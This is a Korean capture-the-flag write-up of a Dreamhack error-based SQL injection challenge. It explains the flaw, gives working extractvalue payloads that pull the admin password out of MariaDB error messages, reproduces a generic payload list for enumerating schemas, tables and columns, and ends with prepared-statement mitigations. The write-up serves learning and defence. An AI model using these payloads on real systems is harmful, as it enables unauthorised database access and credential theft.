# [Dreamhack] error based sql injection
 
| 항목 | 내용 |
|---|---|
| 플랫폼 | Dreamhack Wargame |
| 카테고리 | Web / SQL Injection |
| 난이도 | Silver3 |
 
## 문제 분석
```python
except Exception as e:
    return str(e)
```
이 코드는 쿼리 실행 중 오류가 나면, 그 에러 메시지(str(e))를 화면에 그대로 출력하는 코드다.
따라서 일부러 에러를 발생시켜, 에러 메시지 안에 내가 원하는 데이터가 딸려 나오게 만들면 된다.
 
## 취약점
uid 파라미터를 따옴표로 감싸 쿼리에 그대로 끼워넣고, 에러 발생 시 str(e) 로 에러 메시지를 그대로 출력한다는 점에서 error-based SQLi가 가능해진다.

## 풀이 과정
1. version()을 이용하여 error based injection이 유효하다는 것을 알아보자.
```sql
' AND extractvalue(1, CONCAT(CHAR(126), version())) #
```
결과
```
(1105, "XPATH syntax error: '~10.3.39-MariaDB-0+deb10u1'")
```
error based가 가능하다

2. 테이블 명과 uid=admin 으로 upw를 뽑아보자
```sql
' AND extractvalue(1, concat(CHAR(126), (SELECT upw FROM user WHERE uid='admin'))) #
```
<img width="987" height="62" alt="image" src="https://github.com/user-attachments/assets/b71e00bd-af1a-4bac-adfd-911f4423c9bc" />

플래그가 잘려서 나온다.
extractvalue 에러는 약 32자까지만 보여주기 때문이였다.
substr로 잘라서 여러번 값을 추출하자
```sql
' AND extractvalue(1, concat(CHAR(126), substr((SELECT upw FROM user WHERE uid='admin'), 1, 30))) #
' AND extractvalue(1, concat(CHAR(126), substr((SELECT upw FROM user WHERE uid='admin'), 31, 30))) #
```

catch the flag!
### 참고 — error-based 일반 페이로드 모음
[PayloadsAllTheThings - MySQL Error Based](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MySQL%20Injection.md#mysql-error-based)
```sql
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(CHAR(126),VERSION(),CHAR(126)))--
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(0X3A,(SELECT CONCAT(CHAR(126),schema_name,CHAR(126)) FROM information_schema.schemata LIMIT data_offset,1)))--
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(0X3A,(SELECT CONCAT(CHAR(126),table_name,CHAR(126)) FROM information_schema.TABLES WHERE table_schema=data_column LIMIT data_offset,1)))--
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(0X3A,(SELECT CONCAT(CHAR(126),column_name,CHAR(126)) FROM information_schema.columns WHERE TABLE_NAME=data_table LIMIT data_offset,1)))--
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(0X3A,(SELECT CONCAT(CHAR(126),data_column,CHAR(126)) FROM data_schema.data_table LIMIT data_offset,1)))--
```
 
## 원리
<!-- 왜 이게 통했는지, 본인 말로 -->
extractvalue의 원리
extractvalue()는 원래 XML에서 값을 꺼내는 함수이다.
```
extractvalue(XML문서, XPath경로)
```
첫 번째 인자(XML문서)-> 아무값이나 가능
두 번째 인자(XPath경로) 에는 정상적인 경로 문법이 와야 한다.

근데 여기에 '~'나 ':' 같은 이상한 문자를 넣으면?
-> "이건 올바른 XPath 경로가 아닌데? 하고 에러를 뱉는다.
-> 그런데 그 에러 메시지에 "뭐가 잘못됐는지"를 그대로 보여준다.
바로 이 취약점을 이용한 것이다.
```
XPATH syntax error: '~DH{플래그...}'
```

## 대응 방안
<!-- 어떻게 막나 (예: Prepared Statement / 파라미터 바인딩) -->
Prepared Statement로 입력을 쿼리 구조와 분리하고, 추가로 에러 메시지를 사용자에게 그대로 노출하지 말아야 한다. str(e) 출력을 금한다.

## 배운 점
<!-- 이 문제에서 얻은 것 -->
- error-based는 결과를 안 보여줘도 에러만 보여주면 데이터를 뺄 수 있다.
- extractvalue의 에러 메시지에 32자 제한이 있어서 긴 값은 substr로 쪼개야 한다.
- CHAR(126)(~)로 데이터 경계를 표시한다.
